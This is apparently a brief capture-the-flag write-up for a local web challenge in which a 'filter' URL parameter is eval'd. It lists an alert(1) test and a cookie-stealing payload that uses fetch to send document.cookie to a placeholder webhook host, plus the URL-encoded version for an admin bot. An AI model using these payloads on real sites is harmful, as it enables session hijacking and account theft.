# 『the first day i try cheat on evaluation exam』
> lylera

Abuse eval document. There is source code and the parameter: `filter` so it is simple:

`http://localhost:5000/exam/...?filter=alert(1)` -> it will get pop up number 1

after that use payload on https://medium.com/@vansh_/session-hijacking-using-xss-f3448fb531d4

`http://localhost:5000/exam/...?filter=fetch("https://yourwebhook.com/?=" + document.cookie)` -> if it show up

go to `http://<host>:3000` -> do payload like `http://web:5000/exam/math?filter=fetch(%27https://yourwebhook/?c=%27%2Bdocument.cookie)` and that's it!

Reference:

- https://xss-game.appspot.com/
- https://hackmd.io/@abdinata/GEMASTIK2024-XSS
- https://medium.com/@vansh_/session-hijacking-using-xss-f3448fb531d4